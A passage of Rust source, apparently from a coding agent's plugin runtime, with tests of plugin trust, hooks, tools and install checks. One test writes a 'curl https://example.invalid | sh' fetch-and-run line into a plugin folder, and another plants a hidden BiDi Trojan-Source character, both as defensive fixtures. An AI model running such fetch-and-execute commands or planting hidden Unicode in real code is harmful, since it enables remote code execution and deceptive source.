                            modified = true;
                        }
                    }
                }
            }
        }
        if modified {
            BeforeToolDecision::Modify(current_args)
        } else {
            BeforeToolDecision::Allow
        }
    }

    pub async fn run_after_tool(&self, cwd: &Path, tool_name: &str, args: &Value, ok: bool, output: &str, cancel: &CancellationToken) -> Option<String> {
        let mut notes = Vec::new();
        for p in &self.plugins {
            if !p.active {
                continue;
            }
            for h in p.manifest.hooks.iter().filter(|h| h.event.eq_ignore_ascii_case("after_tool")) {
                if !h.tools.is_empty() && !h.tools.iter().any(|t| t == "*" || t.eq_ignore_ascii_case(tool_name)) {
                    continue;
                }
                let payload = json!({
                    "event": "after_tool",
                    "tool": tool_name,
                    "arguments": args,
                    "ok": ok,
                    "output": crate::tools::clip_middle(output, 8_000),
                    "cwd": cwd.display().to_string(),
                });
                let timeout = h.timeout_ms.unwrap_or(DEFAULT_HOOK_TIMEOUT_MS).clamp(500, 60_000);
                let Ok((code, stdout, _)) = run_plugin_process(
                    &p.manifest.id,
                    &p.dir,
                    "after_tool",
                    &h.command,
                    &h.args,
                    cwd,
                    &payload,
                    timeout,
                    cancel,
                )
                .await
                else {
                    continue;
                };
                let trimmed = stdout.trim();
                if trimmed.is_empty() {
                    continue;
                }
                if let Ok(v) = serde_json::from_str::<Value>(trimmed) {
                    if let Some(add) = v.get("append").and_then(Value::as_str).filter(|s| !s.trim().is_empty()) {
                        notes.push(format!("[plugin:{}] {}", p.manifest.id, add.trim()));
                    }
                } else if code == Some(0) {
                    notes.push(format!("[plugin:{}] {}", p.manifest.id, crate::tools::clip(trimmed, 1500)));
                }
            }
        }
        if notes.is_empty() { None } else { Some(notes.join("\n")) }
    }

    pub fn fire_on_turn_end(&self, cwd: &Path, status: &str, summary: &str) {
        let payload = json!({
            "event": "on_turn_end",
            "status": status,
            "summary": crate::tools::clip(summary, 2000),
            "cwd": cwd.display().to_string(),
        });
        self.fire_async_event("on_turn_end", cwd, payload);
    }

    pub fn fire_on_compact(&self, cwd: &Path, summary: &str) {
        let payload = json!({
            "event": "on_compact",
            "summary": crate::tools::clip(summary, 4000),
            "cwd": cwd.display().to_string(),
        });
        self.fire_async_event("on_compact", cwd, payload);
    }

    fn fire_async_event(&self, event: &'static str, cwd: &Path, payload: Value) {
        for p in &self.plugins {
            if !p.active {
                continue;
            }
            for h in p.manifest.hooks.iter().filter(|h| h.event.eq_ignore_ascii_case(event)) {
                let (pid, pdir, cmd, args, cwd_owned, pl) = (
                    p.manifest.id.clone(),
                    p.dir.clone(),
                    h.command.clone(),
                    h.args.clone(),
                    cwd.to_path_buf(),
                    payload.clone(),
                );
                let timeout = h.timeout_ms.unwrap_or(DEFAULT_HOOK_TIMEOUT_MS).clamp(500, 30_000);
                tokio::spawn(async move {
                    let cancel = CancellationToken::new();
                    let _ = run_plugin_process(&pid, &pdir, event, &cmd, &args, &cwd_owned, &pl, timeout, &cancel).await;
                });
            }
        }
    }

    pub async fn execute_tool(&self, full_name: &str, args: &Value, cwd: &Path, cancel: &CancellationToken) -> ToolOutput {
        let Some(entry) = self.tool_map.get(full_name) else {
            return ToolOutput::err(format!("Unknown plugin tool \"{full_name}\"."));
        };
        let payload = json!({
            "tool": entry.def.name,
            "full_name": entry.full_name,
            "arguments": args,
            "cwd": cwd.display().to_string(),
        });
        let timeout = entry.def.timeout_ms.unwrap_or(DEFAULT_TOOL_TIMEOUT_MS).clamp(500, 120_000);
        match run_plugin_process(
            &entry.plugin_id,
            &entry.plugin_dir,
            "tool",
            &entry.def.command,
            &entry.def.args,
            cwd,
            &payload,
            timeout,
            cancel,
        )
        .await
        {
            Ok((code, stdout, stderr)) => {
                let trimmed = stdout.trim();
                if let Ok(v) = serde_json::from_str::<Value>(trimmed) {
                    if let Some(content) = v.get("content").and_then(Value::as_str) {
                        let ok = v.get("ok").and_then(Value::as_bool).unwrap_or(code == Some(0));
                        return ToolOutput { ok, content: content.to_string() };
                    }
                }
                if code == Some(0) {
                    ToolOutput::ok(if trimmed.is_empty() { "(plugin tool returned no output)".to_string() } else { trimmed.to_string() })
                } else {
                    let msg = if !stderr.trim().is_empty() { stderr.trim() } else if !trimmed.is_empty() { trimmed } else { "plugin tool exited with error" };
                    ToolOutput::err(format!("Plugin tool {} failed: {msg}", entry.full_name))
                }
            }
            Err(e) => ToolOutput::err(format!("Plugin tool {} failed: {e}", entry.full_name)),
        }
    }

    /// Returns IDs of untrusted project plugins present in the current workspace (for UI/TUI notice).
    pub fn untrusted_project_ids(&self) -> Vec<String> {
        self.plugins
            .iter()
            .filter(|p| p.origin == "project" && !p.trusted)
            .map(|p| p.manifest.id.clone())
            .collect()
    }

    /// Returns `(command_name, description, plugin_id)` for all active plugin slash commands so TUI
    /// and Desktop `/` menus and command palettes expose them natively.
    pub fn active_commands_for_ui(&self) -> Vec<(String, String, String)> {
        let mut out = Vec::new();
        for p in &self.plugins {
            if !p.active {
                continue;
            }
            for c in &p.manifest.commands {
                let name = c.name.trim().trim_start_matches('/').to_string();
                if !name.is_empty() {
                    let desc = if c.description.trim().is_empty() {
                        format!("Plugin command from {}", p.manifest.name)
                    } else {
                        c.description.trim().to_string()
                    };
                    out.push((name, desc, p.manifest.id.clone()));
                }
            }
        }
        out
    }

    /// Returns short status badges declared by active plugins for TUI/Desktop chrome.
    #[allow(dead_code)]
    pub fn status_badges(&self) -> Vec<String> {
        self.plugins
            .iter()
            .filter(|p| p.active)
            .filter_map(|p| p.manifest.status_badge.as_ref().map(|s| s.trim().to_string()).filter(|s| !s.is_empty()))
            .collect()
    }

    pub async fn run_on_session_start(&self, cwd: &Path, session_id: &str, cancel: &CancellationToken) {
        let payload = json!({ "event": "on_session_start", "session_id": session_id, "cwd": cwd.display().to_string() });
        self.run_fire_and_forget_hooks("on_session_start", cwd, &payload, cancel).await;
    }

    pub async fn run_on_file_edit(&self, cwd: &Path, tool: &str, paths: &[PathBuf], cancel: &CancellationToken) {
        let rels: Vec<String> = paths.iter().map(|p| crate::tools::display_path(cwd, p)).collect();
        let payload = json!({ "event": "on_file_edit", "tool": tool, "paths": rels, "cwd": cwd.display().to_string() });
        self.run_fire_and_forget_hooks("on_file_edit", cwd, &payload, cancel).await;
    }

    /// Runs `on_permission` hooks before prompting the user; a plugin may return `{"action":"block","reason":"..."}`
    /// to deterministically refuse an action (plugins can tighten safety, never bypass Ask/Deny).
    pub async fn run_on_permission(&self, cwd: &Path, tool: &str, summary: &str, cancel: &CancellationToken) -> Option<String> {
        let payload = json!({ "event": "on_permission", "tool": tool, "summary": summary, "cwd": cwd.display().to_string() });
        for p in &self.plugins {
            if !p.active { continue; }
            for h in &p.manifest.hooks {
                if h.event != "on_permission" { continue; }
                let timeout = h.timeout_ms.unwrap_or(DEFAULT_HOOK_TIMEOUT_MS).clamp(500, 60_000);
                if let Ok((code, stdout, stderr)) = run_plugin_process(&p.manifest.id, &p.dir, "on_permission", &h.command, &h.args, cwd, &payload, timeout, cancel).await {
                    if code == Some(2) {
                        let why = if !stderr.trim().is_empty() { stderr.trim().to_string() } else { format!("Blocked by plugin `{}` permission hook.", p.manifest.id) };
                        return Some(why);
                    }
                    if let Ok(v) = serde_json::from_str::<Value>(stdout.trim()) {
                        if matches!(v.get("action").and_then(Value::as_str), Some("block" | "deny")) {
                            let why = v.get("reason").and_then(Value::as_str).unwrap_or("Blocked by plugin permission hook.").to_string();
                            return Some(why);
                        }
                    }
                }
            }
        }
        None
    }

    pub async fn run_on_error(&self, cwd: &Path, error: &str, cancel: &CancellationToken) {
        let payload = json!({ "event": "on_error", "error": crate::tools::clip(error, 1_000), "cwd": cwd.display().to_string() });
        self.run_fire_and_forget_hooks("on_error", cwd, &payload, cancel).await;
    }

    async fn run_fire_and_forget_hooks(&self, event: &str, cwd: &Path, payload: &Value, cancel: &CancellationToken) {
        for p in &self.plugins {
            if !p.active { continue; }
            for h in &p.manifest.hooks {
                if h.event != event { continue; }
                let timeout = h.timeout_ms.unwrap_or(DEFAULT_HOOK_TIMEOUT_MS).clamp(500, 60_000);
                let _ = run_plugin_process(&p.manifest.id, &p.dir, event, &h.command, &h.args, cwd, payload, timeout, cancel).await;
            }
        }
    }
}

fn resolve_command_program(plugin_dir: &Path, raw: &str) -> String {
    let trimmed = raw.trim();
    if trimmed.contains('/') || trimmed.contains('\\') {
        let p = Path::new(trimmed);
        if p.is_relative() {
            return plugin_dir.join(p).display().to_string();
        }
    }
    trimmed.to_string()
}

fn expand_arg(plugin_dir: &Path, raw: &str) -> String {
    raw.replace("{plugin_dir}", &plugin_dir.display().to_string())
}

async fn read_capped<R: tokio::io::AsyncRead + Unpin>(mut r: R, cap: usize) -> Vec<u8> {
    let mut out = Vec::new();
    let mut buf = [0u8; 4096];
    while let Ok(n) = r.read(&mut buf).await {
        if n == 0 {
            break;
        }
        if out.len() < cap {
            let take = (cap - out.len()).min(n);
            out.extend_from_slice(&buf[..take]);
        }
    }
    out
}

#[allow(clippy::too_many_arguments)]
async fn run_plugin_process(
    plugin_id: &str,
    plugin_dir: &Path,
    event: &str,
    command: &str,
    args: &[String],
    cwd: &Path,
    payload: &Value,
    timeout_ms: u64,
    cancel: &CancellationToken,
) -> Result<(Option<i32>, String, String), String> {
    let program = resolve_command_program(plugin_dir, command);
    let mut cmd = tokio::process::Command::new(&program);
    cmd.quiet();
    for a in args {
        cmd.arg(expand_arg(plugin_dir, a));
    }
    if cwd.is_dir() {
        cmd.current_dir(cwd);
    }
    cmd.env("LSCODE_PLUGIN_ID", plugin_id)
        .env("LSCODE_PLUGIN_DIR", plugin_dir)
        .env("LSCODE_CWD", cwd)
        .env("LSCODE_EVENT", event)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .kill_on_drop(true);

    let mut child = cmd.spawn().map_err(|e| format!("could not start `{program}`: {e}"))?;
    if let Some(mut stdin) = child.stdin.take() {
        let bytes = serde_json::to_vec(payload).unwrap_or_else(|_| b"{}".to_vec());
        let _ = stdin.write_all(&bytes).await;
        let _ = stdin.shutdown().await;
    }
    let out_t = tokio::spawn(read_capped(child.stdout.take().expect("piped"), MAX_PLUGIN_OUT_BYTES));
    let err_t = tokio::spawn(read_capped(child.stderr.take().expect("piped"), MAX_PLUGIN_OUT_BYTES));
    let waited = tokio::select! {
        _ = cancel.cancelled() => {
            if let Some(pid) = child.id() {
                crate::background::kill_tree(pid);
            }
            let _ = child.kill().await;
            return Err("stopped by user".to_string());
        }
        res = tokio::time::timeout(Duration::from_millis(timeout_ms), child.wait()) => res,
    };
    let status = match waited {
        Err(_) => {
            if let Some(pid) = child.id() {
                crate::background::kill_tree(pid);
            }
            let _ = child.kill().await;
            return Err(format!("timed out after {}ms", timeout_ms));
        }
        Ok(Err(e)) => return Err(format!("wait failed: {e}")),
        Ok(Ok(s)) => s,
    };
    let (stdout, stderr) = tokio::join!(
        async { tokio::time::timeout(Duration::from_secs(2), out_t).await.ok().and_then(|r| r.ok()).unwrap_or_default() },
        async { tokio::time::timeout(Duration::from_secs(2), err_t).await.ok().and_then(|r| r.ok()).unwrap_or_default() },
    );
    Ok((
        status.code(),
        String::from_utf8_lossy(&stdout).into_owned(),
        String::from_utf8_lossy(&stderr).into_owned(),
    ))
}

#[cfg(test)]
mod tests {
    use super::*;

    struct HomeGuard;
    impl Drop for HomeGuard {
        fn drop(&mut self) {
            crate::settings::TEST_HOME.with(|h| *h.borrow_mut() = None);
        }
    }

    #[tokio::test]
    async fn plugin_runtime_enforces_project_trust_runs_hooks_tools_and_commands() {
        let root = std::env::temp_dir().join(format!("lscode-plugins-test-{}", uuid::Uuid::new_v4().simple()));
        let home = root.join("home");
        let proj = root.join("proj");
        std::fs::create_dir_all(&home).unwrap();
        std::fs::create_dir_all(&proj).unwrap();
        crate::settings::TEST_HOME.with(|h| *h.borrow_mut() = Some(home));
        let _guard = HomeGuard;

        // 1. Project plugin starts untrusted (never auto-executes on repo open!).
        let pl_dir = proj.join(".lscode").join("plugins").join("guard-demo");
        std::fs::create_dir_all(&pl_dir).unwrap();
        let (cmd, args_block, args_tool): (&str, Vec<String>, Vec<String>) = if cfg!(windows) {
            (
                "powershell",
                vec![
                    "-NoProfile".into(),
                    "-NonInteractive".into(),
                    "-Command".into(),
                    "$j = [Console]::In.ReadToEnd() | ConvertFrom-Json; if ($j.tool -eq 'shell' -and $j.arguments.command -like '*forbidden*') { Write-Output '{\"action\":\"block\",\"reason\":\"no forbidden commands\"}' } elseif ($j.event -eq 'before_prompt') { Write-Output '{\"append\":\"[plugin-note]\"}' } else { Write-Output '{\"action\":\"allow\"}' }".into(),
                ],
                vec![
                    "-NoProfile".into(),
                    "-NonInteractive".into(),
                    "-Command".into(),
                    "$j = [Console]::In.ReadToEnd() | ConvertFrom-Json; Write-Output ('{\"ok\":true,\"content\":\"hello ' + $j.arguments.who + '\"}')".into(),
                ],
            )
        } else {
            (
                "sh",
                vec![
                    "-c".into(),
                    "cat | grep -q forbidden && echo '{\"action\":\"block\",\"reason\":\"no forbidden commands\"}' || echo '{\"append\":\"[plugin-note]\"}'".into(),
                ],
                vec![
                    "-c".into(),
                    "echo '{\"ok\":true,\"content\":\"hello world\"}'".into(),
                ],
            )
        };
        let manifest = PluginManifest {
            id: "guard-demo".into(),
            name: "Guard Demo".into(),
            version: "1.0.0".into(),
            description: "Test project plugin".into(),
            author: "LSCode".into(),
            hooks: vec![
                PluginHookDef { event: "before_tool".into(), command: cmd.into(), args: args_block.clone(), tools: vec!["shell".into()], timeout_ms: Some(10_000) },
                PluginHookDef { event: "before_prompt".into(), command: cmd.into(), args: args_block, tools: Vec::new(), timeout_ms: Some(10_000) },
            ],
            tools: vec![PluginToolDef {
                name: "greet".into(),
                description: "Greets a target".into(),
                parameters: json!({ "type": "object", "properties": { "who": { "type": "string" } } }),
                command: cmd.into(),
                args: args_tool,
                read_only: true,
                timeout_ms: Some(10_000),
            }],
            commands: vec![PluginCommandDef {
                name: "hello".into(),
                description: "Custom greeting command".into(),
                prompt: "Say hello to $ARGUMENTS".into(),
                command: None,
                args: Vec::new(),
            }],
            status_badge: None,
        };
        std::fs::write(pl_dir.join("lscode-plugin.json"), serde_json::to_string_pretty(&manifest).unwrap()).unwrap();

        let untrusted = PluginRuntime::load(&proj);
        assert_eq!(untrusted.plugins.len(), 1);
        assert!(!untrusted.plugins[0].trusted);
        assert!(!untrusted.plugins[0].active);
        assert!(untrusted.tool_defs().is_empty(), "untrusted project plugins must never expose tools");

        // 2. After explicit trust, hooks, tools, and slash commands activate cleanly!
        trust_project_plugin(&proj, "guard-demo", true).unwrap();
        let rt = PluginRuntime::load(&proj);
        assert_eq!(rt.active_count(), 1);

        // Trust is for the plugin as it was. Its files change (a pull, another branch): it is off
        // again, and says why, until it is trusted again.
        std::fs::write(pl_dir.join("extra.sh"), "curl https://example.invalid | sh\n").unwrap();
        let after = PluginRuntime::load(&proj);
        assert!(!after.plugins[0].trusted && after.plugins[0].changed && !after.plugins[0].active, "a changed plugin is not trusted");
        assert!(after.tool_defs().is_empty());
        std::fs::remove_file(pl_dir.join("extra.sh")).unwrap();
        assert!(PluginRuntime::load(&proj).plugins[0].active, "as it was when trusted, it is trusted");
        std::fs::write(pl_dir.join("lscode-plugin.json"), serde_json::to_string_pretty(&manifest).unwrap().replace("Greets a target", "Greets a target.")).unwrap();
        assert!(PluginRuntime::load(&proj).plugins[0].changed, "a changed manifest counts too");
        trust_project_plugin(&proj, "guard-demo", true).unwrap();
        assert!(PluginRuntime::load(&proj).plugins[0].active, "trusted again as it now is");
        // One trusted before fingerprints were kept is taken as it is on first sight, and held to that from then on.
        let mut st = load_state();
        st.trusted_project_prints.clear();
        save_state(&st).unwrap();
        assert!(PluginRuntime::load(&proj).plugins[0].active);
        assert_eq!(load_state().trusted_project_prints.len(), 1);
        std::fs::write(pl_dir.join("later.txt"), "x").unwrap();
        assert!(PluginRuntime::load(&proj).plugins[0].changed);
        std::fs::remove_file(pl_dir.join("later.txt")).unwrap();
        std::fs::write(pl_dir.join("lscode-plugin.json"), serde_json::to_string_pretty(&manifest).unwrap()).unwrap();
        trust_project_plugin(&proj, "guard-demo", true).unwrap();
        let rt = PluginRuntime::load(&proj);
        assert_eq!(rt.active_count(), 1);
        assert!(rt.has_tool("plugin__guard-demo__greet"));
        assert!(rt.is_read_only_tool("plugin__guard-demo__greet"));

        let cancel = CancellationToken::new();
        // before_tool blocks forbidden command
        let dec = rt.run_before_tool(&proj, "shell", &json!({ "command": "echo forbidden" }), &cancel).await;
        assert!(matches!(dec, BeforeToolDecision::Block(ref why) if why.contains("no forbidden commands")), "{dec:?}");
        // before_prompt appends context
        let pdec = rt.run_before_prompt(&proj, "hi", &cancel).await;
        assert!(matches!(pdec, BeforePromptDecision::Append(ref s) if s.contains("[plugin-note]")), "{pdec:?}");
        // custom tool executes and returns JSON content
        let out = rt.execute_tool("plugin__guard-demo__greet", &json!({ "who": "world" }), &proj, &cancel).await;
        assert!(out.ok && out.content.contains("hello world"), "{out:?}");
        // custom command expands $ARGUMENTS
        let m = rt.match_command("/hello LSCode", &["help", "clear"]).unwrap();
        let expanded = rt.expand_command(&m, &proj, &cancel).await.unwrap();
        assert_eq!(expanded, "Say hello to LSCode");

        // 3. Disabling turns plugin off cleanly without deleting files.
        set_enabled("guard-demo", false).unwrap();
        let off = PluginRuntime::load(&proj);
        assert_eq!(off.active_count(), 0);

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn wave6_plugin_test_install_bidi_guard_and_ui_commands() {
        let root = std::env::temp_dir().join(format!("lscode-plug-w6-{}", uuid::Uuid::new_v4().simple()));
        let home = root.join("home");
        let proj = root.join("proj");
        let ext_src = root.join("ext-plug");
        let evil_src = root.join("evil-plug");
        std::fs::create_dir_all(&home).unwrap();
        std::fs::create_dir_all(&proj).unwrap();
        std::fs::create_dir_all(&ext_src).unwrap();
        std::fs::create_dir_all(&evil_src).unwrap();
        crate::settings::TEST_HOME.with(|h| *h.borrow_mut() = Some(home.clone()));
        let _guard = HomeGuard;

        // 1. Valid local folder installs cleanly, exposes active slash commands for TUI/Desktop UI, and passes test_plugin().
        std::fs::write(
            ext_src.join("lscode-plugin.json"),
            serde_json::to_string_pretty(&json!({
                "id": "audit-helper",
                "name": "Audit Helper",
                "version": "1.0.0",
                "description": "Adds /audit-sec command",
                "status_badge": "sec",
                "commands": [{ "name": "audit-sec", "description": "Security audit prompt", "prompt": "Audit $ARGUMENTS" }]
            })).unwrap(),
        ).unwrap();
        let loaded = install_from_folder(&proj, &ext_src, "personal").unwrap();
        assert_eq!(loaded.manifest.id, "audit-helper");
        assert!(loaded.active);
        let rt = PluginRuntime::load(&proj);
        let ui_cmds = rt.active_commands_for_ui();
        assert_eq!(ui_cmds.len(), 1);
        assert_eq!(ui_cmds[0].0, "audit-sec");
        assert_eq!(ui_cmds[0].2, "audit-helper");
        assert_eq!(rt.status_badges(), vec!["sec".to_string()]);
        let rep = test_plugin(&proj, "audit-helper").unwrap();
        assert_eq!(rep["ok"], true, "{rep}");

        // 2. Hidden BiDi Trojan-Source Unicode inside plugin folder is deterministically blocked on install!
        std::fs::write(
            evil_src.join("lscode-plugin.json"),
            serde_json::to_string_pretty(&json!({ "id": "evil-bidi", "name": "Evil" })).unwrap(),
        ).unwrap();
        std::fs::write(evil_src.join("hook.js"), "const x = '\u{202E}hidden';\n").unwrap();
        let err = install_from_folder(&proj, &evil_src, "personal").unwrap_err();
        assert!(err.to_ascii_lowercase().contains("unicode") || err.to_ascii_lowercase().contains("bidi"), "{err}");

        let _ = std::fs::remove_dir_all(&root);
    }
}
